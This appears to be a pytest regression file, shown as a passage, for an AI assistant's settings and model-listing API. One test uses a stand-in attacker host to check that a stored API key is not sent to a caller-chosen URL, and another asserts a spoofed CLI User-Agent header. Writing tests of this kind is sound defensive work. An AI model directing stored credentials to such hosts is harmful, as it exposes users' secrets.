"""Regression tests for the extracted settings/model API router."""

from __future__ import annotations

import asyncio
import logging
import os
import threading
from dataclasses import dataclass, replace
from pathlib import Path
from typing import Any

import httpx
import pytest
from dotenv import dotenv_values
from fastapi.testclient import TestClient
from pydantic import BaseModel, Field

from nymeria.api.routers import settings as settings_router
from nymeria.config.model_capabilities import get_context_limit, get_model_defaults
from nymeria.api.schemas.settings import server_settings_env_mapping
from nymeria.core.accounts import AccountsRepo
from nymeria.triggers import api as api_module

# A configured chain (the code default is no chain); tests that need one say so.
FALLBACK_CHAIN = "anthropic:claude-haiku-4-5-20251001"


@dataclass
class FakeLLMConfig:
    provider: str = "anthropic"
    model: str = "claude-test"
    max_tokens: int | None = 4096
    api_key: str | None = None
    provider_route: str | None = None


@dataclass
class FakeSettings:
    project_root: Path
    data_dir: Path
    llm_provider: str = "anthropic"
    llm_model: str = "claude-test"
    llm_background_model: str | None = None
    llm_background_base_url: str | None = None
    llm_fallback_models: str = FALLBACK_CHAIN
    llm_temperature: float = 1.0
    llm_max_tokens: int | None = None
    llm_top_p: float | None = None
    llm_top_k: int | None = None
    llm_frequency_penalty: float | None = None
    llm_presence_penalty: float | None = None
    llm_reasoning_effort: str | None = None
    llm_extended_thinking: bool = False
    llm_thinking_display: str = "summarized"
    dynamic_tool_binding: bool = False
    sequential_tool_execution: bool = False
    hooks_enabled: bool = True
    agent_command_access: str = "full"
    agent_command_access_threads: str = ""
    # A free-text, naturally multi-line field (#156): the reload half of the
    # newline slice compares the live value against what the reader decodes.
    twitch_system_prompt: str | None = None
    # Carries a REAL constraint (see _TwitchBufferSize below), so the reload
    # path's invalid-value branch is reachable: in production the thing that
    # raises is `Settings()` itself, which this dataclass is standing in for.
    twitch_buffer_size: int = 500
    # Deliberately NOT in the writable settings surface, so a reload can move a
    # field no PATCH could ever have written (#302 restart reporting).
    api_port: int = 8000
    llm_use_model_defaults: bool = False
    llm_base_url: str | None = None
    llm_context_length: int | None = None
    llm_ollama_num_ctx: int | None = None
    llm_provider_route: str | None = None
    openai_api_mode: str | None = "responses"
    llm_stream_max_retries: int = 2
    llm_stream_retry_initial_delay: float = 1.0
    llm_stream_retry_max_delay: float = 8.0
    llm_fallback_hold_seconds: int = 7200
    llm_fallback_reclaim_interval_seconds: int = 600
    llm_fallback_switch_mode: str = "auto"
    llm_fallback_prompt_timeout_seconds: int = 180
    llm_refusal_swap_mode: str = "ask"
    context_management: str = "none"
    compact_threshold: float = 0.8
    compact_threshold_mode: str = "percentage"
    compact_threshold_tokens: int = 100_000
    compact_keep_messages: int = 4
    idle_compact_enabled: bool = False
    idle_compact_after_seconds: int = 210
    idle_compact_min_mode: str = "tokens"
    idle_compact_min_tokens: int = 100_000
    idle_compact_min_pct: int = 85
    idle_compact_cache_aware: bool = False
    sliding_window_cycles: int = 20
    tool_output_max_chars: int = 100000
    tool_timeout: int = 300
    callable_wait_max_seconds: int = 600
    tool_timing_in_results: bool = False
    global_memory_char_limit: int = 22_000
    thread_memory_char_limit: int = 42_000
    team_memory_char_limit: int = 32_000
    memory_max_entries: int = 1000
    memory_value_max_chars: int = 1000
    agent_max_iterations: int = 500
    user_timezone: str = "UTC"
    log_level: str = "INFO"
    watchdog_enabled: bool = True
    watchdog_interval_minutes: int = 5
    todo_staleness_minutes: int = 20
    activity_retention_hours: int = 12
    dream_default_min_interval_hours: int = 6
    dream_default_min_idle_minutes: int = 30
    dream_default_min_turns_since_last: int = 10
    dream_default_model: str | None = None
    tts_provider: str = "none"
    tts_base_url: str | None = None
    tts_api_key: str | None = None
    tts_model: str = "tts-1-hd"
    tts_voice: str = "nova"
    tts_output_format: str = "mp3"
    tts_speed: float = 1.0
    stt_provider: str = "none"
    stt_base_url: str | None = None
    stt_api_key: str | None = None
    groq_api_key: str | None = None
    stt_model: str = "gpt-4o-mini-transcribe"
    stt_language: str | None = None
    voice_default_thread_id: str | None = None
    openai_api_key: str | None = None
    openai_direct_api_key: str | None = None
    anthropic_api_key: str | None = "anthropic-token"
    anthropic_direct_api_key: str | None = None
    openrouter_api_key: str | None = None
    embedding_api_key: str | None = None
    perplexity_api_key: str | None = None
    perplexity_search_model: str = "sonar-pro"
    gemini_api_key: str | None = None
    gemini_direct_api_key: str | None = None
    embedding_provider: str = "openai"
    embedding_model: str = "text-embedding-3-small"
    embedding_dimensions: int | None = None
    embedding_base_url: str | None = None
    embedding_input_type: str | None = None
    rag_retrieval_mode: str = "hybrid"
    rag_embed_tool_results: bool = True
    rag_rerank_enabled: bool = False
    rag_rerank_provider: str = "llm"
    rag_rerank_model: str | None = None
    nymeria_api_key: str | None = "legacy-secret"
    nymeria_data_dir: str | None = None
    redis_enabled: bool = False
    redis_url: str | None = None
    postgres_uri: str | None = None
    fcm_enabled: bool = False
    fcm_credentials_json: str | None = None
    nymeria_debug: bool = False
    api_docs_enabled: bool = False
    cors_origins_list: list[str] | None = None

    def __post_init__(self) -> None:
        if self.cors_origins_list is None:
            self.cors_origins_list = [
                "http://localhost:1420",
                "tauri://localhost",
                "http://tauri.localhost",
                "https://tauri.localhost",
                "http://localhost:8000",
            ]

    def get_api_key_for_provider(self) -> str | None:
        if self.llm_provider == "openai":
            return self.openai_api_key
        if self.llm_provider == "anthropic":
            return self.anthropic_direct_api_key or self.anthropic_api_key
        if self.llm_provider == "openrouter":
            return self.openrouter_api_key
        return None

    @property
    def soul_path(self) -> Path:
        return self.data_dir / "soul.md"

    @property
    def system_prompt_override_path(self) -> Path:
        return self.data_dir / "system_prompt.md"

    def load_soul(self) -> str:
        override = self.system_prompt_override_path
        if override.exists():
            text = override.read_text(encoding="utf-8").strip()
            if text:
                return text
        if self.soul_path.exists():
            return self.soul_path.read_text(encoding="utf-8")
        return "You are Nymeria, a helpful AI assistant."

    @property
    def dream_prompt_path(self) -> Path:
        return self.data_dir / "dream_prompt_default.md"

    @property
    def dream_prompt_override_path(self) -> Path:
        return self.data_dir / "dream_prompt.md"

    @property
    def dream_kickoff_path(self) -> Path:
        return self.data_dir / "dream_kickoff_default.md"

    @property
    def dream_kickoff_override_path(self) -> Path:
        return self.data_dir / "dream_kickoff.md"

    def _load_with_override(self, default_path: Path, override_path: Path, fallback: str) -> str:
        if override_path.exists():
            text = override_path.read_text(encoding="utf-8").strip()
            if text:
                return text
        if default_path.exists():
            return default_path.read_text(encoding="utf-8")
        return fallback

    def load_dream_prompt(self) -> str:
        return self._load_with_override(
            self.dream_prompt_path, self.dream_prompt_override_path, "default-dream-sys"
        )

    def load_dream_kickoff_prompt(self) -> str:
        return self._load_with_override(
            self.dream_kickoff_path,
            self.dream_kickoff_override_path,
            "default-dream-kickoff",
        )


class _TwitchBufferSize(BaseModel):
    """Mirrors the real `Settings.twitch_buffer_size` bound (ge=50, le=5000).

    A pydantic model rather than a hand-rolled check so the failure raised is
    the real `ValidationError` the settings router branches on, with a real
    field name in its `loc`.
    """

    twitch_buffer_size: int = Field(ge=50, le=5000)


class FakeSettingsProvider:
    def __init__(self, settings: FakeSettings):
        self.settings = settings
        self.cache_clear_count = 0

    def __call__(self) -> FakeSettings:
        return self.settings

    def cache_clear(self) -> None:
        self.cache_clear_count += 1

        def env_float(name: str, default: float) -> float:
            value = os.environ.get(name)
            return default if value is None else float(value)

        def env_int(name: str, default: int) -> int:
            value = os.environ.get(name)
            return default if value is None else int(value)

        def env_optional_int(name: str, default: int | None) -> int | None:
            value = os.environ.get(name)
            return default if value is None else int(value) if value else None

        def env_optional_str(name: str, default: str | None) -> str | None:
            value = os.environ.get(name)
            return default if value is None else (value or None)

        def env_bool(name: str, default: bool) -> bool:
            value = os.environ.get(name)
            return default if value is None else value.strip().lower() in ("1", "true", "yes", "on")

        self.settings = replace(
            self.settings,
            llm_model=os.environ.get("LLM_MODEL", self.settings.llm_model),
            llm_reasoning_effort=env_optional_str(
                "LLM_REASONING_EFFORT",
                self.settings.llm_reasoning_effort,
            ),
            llm_background_model=os.environ.get(
                "LLM_BACKGROUND_MODEL",
                self.settings.llm_background_model,
            ),
            llm_fallback_models=os.environ.get(
                "LLM_FALLBACK_MODELS",
                self.settings.llm_fallback_models,
            ),
            tts_provider=os.environ.get("TTS_PROVIDER", self.settings.tts_provider),
            # A restart-required key, so a reload's `restart_required` verdict
            # can be exercised end to end (#302) and not just at the registry.
            embedding_provider=os.environ.get(
                "EMBEDDING_PROVIDER",
                self.settings.embedding_provider,
            ),
            compact_threshold=env_float(
                "COMPACT_THRESHOLD",
                self.settings.compact_threshold,
            ),
            compact_threshold_mode=os.environ.get(
                "COMPACT_THRESHOLD_MODE",
                self.settings.compact_threshold_mode,
            ),
            compact_threshold_tokens=env_int(
                "COMPACT_THRESHOLD_TOKENS",
                self.settings.compact_threshold_tokens,
            ),
            idle_compact_enabled=os.environ.get(
                "IDLE_COMPACT_ENABLED", str(self.settings.idle_compact_enabled)
            ).lower()
            == "true",
            idle_compact_after_seconds=env_int(
                "IDLE_COMPACT_AFTER_SECONDS",
                self.settings.idle_compact_after_seconds,
            ),
            idle_compact_min_mode=os.environ.get(
                "IDLE_COMPACT_MIN_MODE", self.settings.idle_compact_min_mode
            ),
            idle_compact_min_tokens=env_int(
                "IDLE_COMPACT_MIN_TOKENS", self.settings.idle_compact_min_tokens
            ),
            idle_compact_min_pct=env_int(
                "IDLE_COMPACT_MIN_PCT", self.settings.idle_compact_min_pct
            ),
            idle_compact_cache_aware=os.environ.get(
                "IDLE_COMPACT_CACHE_AWARE",
                str(self.settings.idle_compact_cache_aware),
            ).lower()
            == "true",
            llm_fallback_reclaim_interval_seconds=env_int(
                "LLM_FALLBACK_RECLAIM_INTERVAL_SECONDS",
                self.settings.llm_fallback_reclaim_interval_seconds,
            ),
            llm_context_length=env_optional_int(
                "LLM_CONTEXT_LENGTH",
                self.settings.llm_context_length,
            ),
            llm_ollama_num_ctx=env_optional_int(
                "LLM_OLLAMA_NUM_CTX",
                self.settings.llm_ollama_num_ctx,
            ),
            anthropic_api_key=os.environ.get(
                "ANTHROPIC_API_KEY",
                self.settings.anthropic_api_key,
            ),
            anthropic_direct_api_key=os.environ.get(
                "ANTHROPIC_DIRECT_API_KEY",
                self.settings.anthropic_direct_api_key,
            ),
            openai_api_key=os.environ.get(
                "OPENAI_API_KEY",
                self.settings.openai_api_key,
            ),
            openai_direct_api_key=os.environ.get(
                "OPENAI_DIRECT_API_KEY",
                self.settings.openai_direct_api_key,
            ),
            openrouter_api_key=os.environ.get(
                "OPENROUTER_API_KEY",
                self.settings.openrouter_api_key,
            ),
            embedding_api_key=os.environ.get(
                "EMBEDDING_API_KEY",
                self.settings.embedding_api_key,
            ),
            gemini_api_key=os.environ.get(
                "GEMINI_API_KEY",
                self.settings.gemini_api_key,
            ),
            gemini_direct_api_key=os.environ.get(
                "GEMINI_DIRECT_API_KEY",
                self.settings.gemini_direct_api_key,
            ),
            perplexity_api_key=os.environ.get(
                "PERPLEXITY_API_KEY",
                self.settings.perplexity_api_key,
            ),
            global_memory_char_limit=env_int(
                "GLOBAL_MEMORY_CHAR_LIMIT",
                self.settings.global_memory_char_limit,
            ),
            thread_memory_char_limit=env_int(
                "THREAD_MEMORY_CHAR_LIMIT",
                self.settings.thread_memory_char_limit,
            ),
            team_memory_char_limit=env_int(
                "TEAM_MEMORY_CHAR_LIMIT",
                self.settings.team_memory_char_limit,
            ),
            sequential_tool_execution=env_bool(
                "SEQUENTIAL_TOOL_EXECUTION",
                self.settings.sequential_tool_execution,
            ),
            hooks_enabled=env_bool(
                "HOOKS_ENABLED",
                self.settings.hooks_enabled,
            ),
            twitch_system_prompt=env_optional_str(
                "TWITCH_SYSTEM_PROMPT",
                self.settings.twitch_system_prompt,
            ),
            # The one field here that VALIDATES rather than just parses, and
            # the reason is the reload path: `POST /settings/reload` cannot
            # check a value before it is in `os.environ`, so it applies, sees
            # the construction fail, and rolls back. A dataclass never fails to
            # construct, so without this the rollback branch is untestable.
            twitch_buffer_size=_TwitchBufferSize(
                twitch_buffer_size=env_int(
                    "TWITCH_BUFFER_SIZE", self.settings.twitch_buffer_size
                )
            ).twitch_buffer_size,
            api_port=env_int("API_PORT", self.settings.api_port),
        )


class FakeAgent:
    def __init__(self, data_dir: Path, llm_config: FakeLLMConfig | None = None):
        self.accounts_repo = AccountsRepo(data_dir / "accounts.db")
        self.synced_tools = 0
        self.llm_config = llm_config or FakeLLMConfig()
        # Populated by the settings-apply path on first PATCH; typed as the
        # post-apply FakeSettings so the test assertions type-check.
        self.settings: FakeSettings = None  # type: ignore[bad-assignment]
        self._graph_cache_lock = threading.Lock()
        self._user_graphs = {"user": object()}
        self._async_user_graphs = {"user": object()}
        self._base_system_prompt = "base"
        self._default_graph = None
        self._default_async_graph = None
        self.graph_rebuilds: list[str] = []
        self.prompt_reloads = 0

    def reload_base_system_prompt(self) -> str:
        if self.settings is not None:
            self._base_system_prompt = self.settings.load_soul()
        self.prompt_reloads += 1
        return self._base_system_prompt

    def _rebuild_default_graphs(self) -> None:
        # Mirror the real agent contract: clear the per-thread caches under the
        # lock, then rebuild the defaults via the build stubs (which record
        # "sync"/"async" in graph_rebuilds).
        with self._graph_cache_lock:
            self._user_graphs.clear()
            self._async_user_graphs.clear()
        self._default_graph = self._build_graph_with_prompt(self._base_system_prompt)
        self._default_async_graph = self._build_async_graph_with_prompt(
            self._base_system_prompt
        )

    def sync_agent_tools(self) -> None:
        self.synced_tools += 1

    def _get_llm_config_for_thread(self, thread_id: str) -> FakeLLMConfig:
        return self.llm_config

    def _build_graph_with_prompt(self, prompt: str):
        self.graph_rebuilds.append("sync")
        return {"prompt": prompt, "kind": "sync"}

    def _build_async_graph_with_prompt(self, prompt: str):
        self.graph_rebuilds.append("async")
        return {"prompt": prompt, "kind": "async"}


def _client(
    monkeypatch,
    tmp_path: Path,
    *,
    settings: FakeSettings | None = None,
    llm_config: FakeLLMConfig | None = None,
) -> tuple[TestClient, FakeAgent, str, FakeSettingsProvider]:
    settings = settings or FakeSettings(project_root=tmp_path, data_dir=tmp_path)
    provider = FakeSettingsProvider(settings)
    monkeypatch.setattr(api_module, "get_settings", provider)

    agent = FakeAgent(settings.data_dir, llm_config=llm_config)
    client = TestClient(api_module.create_api_app(agent))  # type: ignore[bad-argument-type]
    agent.accounts_repo.create_user(
        "admin",
        "admin@example.com",
        "Admin",
        role="admin",
    )
    token = agent.accounts_repo.issue_token("admin")
    return client, agent, token, provider


def _auth(token: str) -> dict[str, str]:
    return {"Authorization": f"Bearer {token}"}


class FakeAsyncClient:
    response_status = 200
    response_body: dict | None = None
    calls: list[dict] = []

    def __init__(self, *, timeout: float):
        self.timeout = timeout

    async def __aenter__(self):
        return self

    async def __aexit__(self, exc_type, exc, tb):
        return None

    async def post(self, url: str, *, headers: dict, json: dict):
        self.calls.append({
            "url": url,
            "headers": headers,
            "json": json,
            "timeout": self.timeout,
        })
        request = httpx.Request("POST", url)
        return httpx.Response(
            self.response_status,
            json=self.response_body or {"ok": True},
            request=request,
        )

    async def get(self, url: str, *, headers: dict):
        self.calls.append({
            "url": url,
            "headers": headers,
            "timeout": self.timeout,
        })
        request = httpx.Request("GET", url)
        return httpx.Response(
            self.response_status,
            json=self.response_body or {"data": []},
            request=request,
        )


def test_llm_provider_test_is_admin_only_and_does_not_call_provider(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, _admin_token, _provider = _client(monkeypatch, tmp_path)
    _agent.accounts_repo.create_user("alice", "alice@example.com", "Alice")
    user_token = _agent.accounts_repo.issue_token("alice")

    response = client.post(
        "/settings/llm/test",
        headers=_auth(user_token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "api_key": "sk-test",
        },
    )

    assert response.status_code == 403
    assert FakeAsyncClient.calls == []


def test_llm_provider_test_normalizes_openai_cliproxy_base_url(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "api_key": "cpx-secret-key",
            "llm_base_url": "http://localhost:8317",
            "openai_api_mode": "responses",
        },
    )

    assert response.status_code == 200
    assert response.json() == {
        "ok": True,
        "provider": "openai",
        "model": "gpt-test",
        "message": "Provider test succeeded.",
        "openai_api_mode": "responses",
        "provider_route": "native",
        "status_code": None,
        "error_type": None,
    }
    assert FakeAsyncClient.calls[0]["url"] == "http://localhost:8317/v1/responses"
    assert FakeAsyncClient.calls[0]["headers"]["Authorization"] == "Bearer cpx-secret-key"
    assert FakeAsyncClient.calls[0]["json"]["max_output_tokens"] == 16


def test_llm_provider_test_takes_the_proxys_key_for_another_provider_on_the_proxy(
    tmp_path: Path,
    monkeypatch,
):
    # No key in the request: the probe resolves the one a turn on this route
    # is sent. Before, it sent the OpenAI slot's vendor key to the proxy and
    # reported 401 for a route the runtime serves.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_provider="anthropic",
        llm_base_url="http://cli-proxy-api:8317",
        anthropic_api_key="cpx-gateway-key",
        openai_api_key="sk-vendor-key",
    )
    client, _agent, token, _provider = _client(monkeypatch, tmp_path, settings=settings)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "llm_base_url": "http://cli-proxy-api:8317/v1",
            "openai_api_mode": "responses",
        },
    )

    assert response.status_code == 200
    assert response.json()["ok"] is True
    call = FakeAsyncClient.calls[0]
    assert call["url"] == "http://cli-proxy-api:8317/v1/responses"
    assert call["headers"]["Authorization"] == "Bearer cpx-gateway-key"


def test_llm_provider_test_uses_anthropic_proxy_root_and_cloak_header(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "anthropic",
            "llm_model": "claude-test",
            "api_key": "cpx-secret-key",
            "llm_base_url": "http://localhost:8318",
        },
    )

    assert response.status_code == 200
    assert response.json()["ok"] is True
    assert FakeAsyncClient.calls[0]["url"] == "http://localhost:8318/v1/messages"
    assert FakeAsyncClient.calls[0]["headers"]["x-api-key"] == "cpx-secret-key"
    assert FakeAsyncClient.calls[0]["headers"]["User-Agent"] == "claude-cli/2.1.113"


def test_llm_provider_test_uses_google_native_wire_on_cliproxy_root(
    tmp_path: Path,
    monkeypatch,
):
    """The antigravity native route (catalog 2026-08-07): provider google
    with a CLIProxy root base must probe the /v1beta generateContent
    surface with x-goog-api-key. The old fallthrough built
    {root}/chat/completions, which 404s at the proxy root, so credential
    verify was permanently inconclusive and the desktop wizard's Save
    (gated on a passing test) could not complete for antigravity."""
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {
        "candidates": [{"content": {"parts": [{"text": "ok"}]}}]
    }
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "google",
            "llm_model": "gemini-3.6-flash-high",
            "api_key": "cpx-secret-key",
            "llm_base_url": "http://localhost:8318",
        },
    )

    assert response.status_code == 200
    assert response.json()["ok"] is True
    assert (
        FakeAsyncClient.calls[0]["url"]
        == "http://localhost:8318/v1beta/models/gemini-3.6-flash-high:generateContent"
    )
    assert FakeAsyncClient.calls[0]["headers"]["x-goog-api-key"] == "cpx-secret-key"
    assert "Authorization" not in FakeAsyncClient.calls[0]["headers"]
    assert FakeAsyncClient.calls[0]["json"]["contents"][0]["parts"][0]["text"]


def test_llm_provider_test_redacts_secret_from_failure_response(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 401
    FakeAsyncClient.response_body = {
        "error": {"message": "Rejected gatekeeper key cpx-secret-key"}
    }
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "api_key": "cpx-secret-key",
            "llm_base_url": "http://localhost:8317/v1",
        },
    )

    assert response.status_code == 200
    body = response.json()
    assert body["ok"] is False
    assert body["status_code"] == 401
    assert body["error_type"] == "http_error"
    assert "cpx-secret-key" not in body["message"]
    assert "[redacted]" in body["message"]


def test_llm_provider_test_does_not_persist_submitted_key(
    tmp_path: Path,
    monkeypatch,
):
    monkeypatch.delenv("OPENAI_API_KEY", raising=False)
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"ok": True}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, provider = _client(monkeypatch, tmp_path)

    response = client.post(
        "/settings/llm/test",
        headers=_auth(token),
        json={
            "llm_provider": "openai",
            "llm_model": "gpt-test",
            "api_key": "sk-transient-test",
        },
    )

    assert response.status_code == 200
    assert response.json()["ok"] is True
    assert not (tmp_path / ".env").exists()
    assert os.environ.get("OPENAI_API_KEY") is None
    assert provider.cache_clear_count == 0


def test_get_llm_provider_catalog_includes_openai_compatible_providers(
    tmp_path: Path,
    monkeypatch,
):
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get("/settings/llm/providers", headers=_auth(token))

    assert response.status_code == 200
    providers = {entry["id"]: entry for entry in response.json()}
    assert providers["openai"]["supports_responses"] is True
    assert providers["google"]["supported_routes"] == ["native", "openai_compat"]
    assert providers["google"]["default_route"] == "native"
    assert providers["ollama"]["supported_routes"] == ["native", "openai_compat"]
    assert providers["ollama"]["openai_compat_base_url"] == "http://localhost:11434/v1"
    assert providers["groq"]["api_format"] == "openai_chat"
    assert "GROQ_API_KEY" in providers["groq"]["api_key_env_vars"]
    assert providers["cohere"]["default_base_url"] == "https://api.cohere.ai/compatibility/v1"
    assert providers["stepfun"]["default_base_url"] == "https://api.stepfun.ai/v1"
    assert providers["alibaba-coding-plan"]["default_base_url"] == "https://coding-intl.dashscope.aliyuncs.com/v1"
    assert providers["byteplus"]["default_base_url"] == "https://ark.ap-southeast.bytepluses.com/api/v3"
    assert providers["v0"]["docs_url"] == "https://vercel.com/docs/v0/api"


def test_available_models_uses_provider_endpoint_and_caches_metadata(
    tmp_path: Path,
    monkeypatch,
):
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {
        "data": [
            {
                "id": "provider/test-context-model",
                "name": "Test Context Model",
                "context_length": 64000,
                "top_provider": {"max_completion_tokens": 4096},
                "supported_parameters": ["tools", "temperature"],
                "default_parameters": {
                    "temperature": 0.7,
                    "top_p": 0.95,
                    "frequency_penalty": 0.2,
                },
                "architecture": {
                    "input_modalities": ["text"],
                    "tokenizer": "GPT",
                },
            }
        ]
    }
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    response = client.get(
        "/models/available?provider=lmstudio&base_url=http://localhost:1234/v1",
        headers=_auth(token),
    )

    assert response.status_code == 200
    body = response.json()
    assert FakeAsyncClient.calls[0]["url"] == "http://localhost:1234/v1/models"
    assert body[0]["id"] == "provider/test-context-model"
    assert body[0]["context_length"] == 64000
    assert body[0]["max_completion_tokens"] == 4096
    assert body[0]["supported_parameters"] == ["tools", "temperature"]
    assert body[0]["default_temperature"] == 0.7
    assert body[0]["default_top_p"] == 0.95
    assert body[0]["default_frequency_penalty"] == 0.2
    # Effort ladder computed with the effective provider of the listing
    # (lmstudio here: unknown family, conservative default ladder).
    assert body[0]["supported_reasoning_efforts"] == [
        "off", "low", "medium", "high",
    ]
    assert body[0]["max_reasoning_effort"] == "high"
    # The flag the settings pages read to offer "Thinking display" at all.
    assert body[0]["supports_thinking_updates"] is False
    assert get_context_limit("provider/test-context-model") == 64000
    assert get_model_defaults("provider/test-context-model") == {
        "temperature": 0.7,
        "top_p": 0.95,
        "frequency_penalty": 0.2,
    }


def test_available_models_google_native_lists_gemini_shape(
    tmp_path: Path,
    monkeypatch,
):
    """provider=google lists via the native /v1beta/models wire (W6, backlog
    close-out of the 2026-08-09 incident: this used to fall through to the
    unconditional empty return, and the resulting "No models returned"
    pushed a blind, unserved model pick)."""
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {
        "models": [
            {
                "name": "models/gemini-3.6-flash-high",
                "displayName": "Gemini 3.6 Flash High",
                "inputTokenLimit": 1048576,
                "outputTokenLimit": 65536,
                "supportedGenerationMethods": ["generateContent", "countTokens"],
            },
            {
                # Not chat-pickable: filtered out by generation-method.
                "name": "models/gemini-embedding-001",
                "supportedGenerationMethods": ["embedContent"],
            },
            {
                # No declared methods: kept (lenient when the listing is bare).
                "name": "models/gemini-flash-latest",
            },
        ]
    }
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    try:
        response = client.get(
            "/models/available?provider=google&base_url=http://localhost:8318",
            headers=_auth(token),
        )
        assert response.status_code == 200
        body = response.json()
        call = FakeAsyncClient.calls[0]
        assert call["url"] == "http://localhost:8318/v1beta/models"
        # Gemini wire auth: x-goog-api-key, never a Bearer header.
        assert "x-goog-api-key" in call["headers"]
        assert "Authorization" not in call["headers"]
        assert [m["id"] for m in body] == [
            "gemini-3.6-flash-high",
            "gemini-flash-latest",
        ]
        assert body[0]["name"] == "Gemini 3.6 Flash High"
        assert body[0]["context_length"] == 1048576
        assert body[0]["max_completion_tokens"] == 65536
    finally:
        FakeAsyncClient.response_status = 200
        FakeAsyncClient.response_body = None
        FakeAsyncClient.calls = []


def test_available_models_google_never_sends_a_stored_key_to_a_named_host(
    tmp_path: Path,
    monkeypatch,
):
    """The new google listing branch honors the same caller-named-destination
    credential gate as the anthropic branch (differential, same rationale as
    the anthropic test above: the control leg proves the stored key DOES ride
    to the configured destination, so the attack leg's absence is the gate)."""
    stored_key = "gemini-stored-token"
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"models": []}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(
        project_root=tmp_path, data_dir=tmp_path, gemini_api_key=stored_key
    )
    client, agent, _admin_token, _provider = _client(
        monkeypatch, tmp_path, settings=settings
    )
    agent.accounts_repo.create_user("mallory", "mallory@example.com", "Mallory")
    user_token = agent.accounts_repo.issue_token("mallory")

    try:
        # Control: configured destination, the stored key is expected to ride.
        configured = client.get(
            "/models/available?provider=google", headers=_auth(user_token)
        )
        assert configured.status_code == 200
        control_call = FakeAsyncClient.calls[-1]
        assert "generativelanguage.googleapis.com" in control_call["url"]
        assert control_call["headers"].get("x-goog-api-key") == stored_key, (
            "control leg did not carry the stored key, so this test cannot "
            f"prove the gate does anything: {control_call['headers']}"
        )

        # The gate: same user, same provider, caller-named destination.
        before = len(FakeAsyncClient.calls)
        attacked = client.get(
            "/models/available"
            "?provider=google&base_url=http://attacker.invalid",
            headers=_auth(user_token),
        )
        assert attacked.status_code == 200
        new_calls = FakeAsyncClient.calls[before:]
        assert all(
            stored_key not in call["headers"].values() for call in new_calls
        ), f"stored google key leaked to a caller-named host: {new_calls}"
    finally:
        FakeAsyncClient.response_status = 200
        FakeAsyncClient.response_body = None
        FakeAsyncClient.calls = []


def test_available_models_returns_empty_on_provider_http_error(
    tmp_path: Path,
    monkeypatch,
):
    # A provider-side rejection (401 here) is logged distinctly but still
    # collapses to the "[] == no models" contract the frontend relies on
    # (optimization slice 10 F10).
    FakeAsyncClient.response_status = 401
    FakeAsyncClient.response_body = {"error": {"message": "invalid api key"}}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    client, _agent, token, _provider = _client(monkeypatch, tmp_path)

    try:
        response = client.get(
            "/models/available?provider=lmstudio&base_url=http://localhost:1234/v1",
            headers=_auth(token),
        )
        assert response.status_code == 200
        assert response.json() == []
        assert FakeAsyncClient.calls[0]["url"] == "http://localhost:1234/v1/models"
    finally:
        # Reset the shared class attribute so later tests see a clean 200.
        FakeAsyncClient.response_status = 200
        FakeAsyncClient.response_body = None


def test_available_models_sends_the_gateway_key_to_a_cliproxy_anthropic_destination(
    tmp_path: Path,
    monkeypatch,
):
    # The reference deployment's shape: ANTHROPIC_API_KEY is CLIProxy's own
    # key and ANTHROPIC_DIRECT_API_KEY a real pay-per-token key. The probe
    # used to prefer the direct key for every destination, CLIProxy answered
    # 401, and a deployment holding both keys listed no Anthropic models.
    FakeAsyncClient.response_status = 200
    FakeAsyncClient.response_body = {"data": [{"id": "claude-opus-5-5"}]}
    FakeAsyncClient.calls = []
    monkeypatch.setattr(httpx, "AsyncClient", FakeAsyncClient)
    settings = FakeSettings(
        project_root=tmp_path,
        data_dir=tmp_path,
        llm_provider="anthropic",
        llm_base_url="http://cli-proxy-api:8317",
        anthropic_api_key="cpx-gateway-key",
        anthropic_direct_api_key="sk-ant-direct-key",
    )
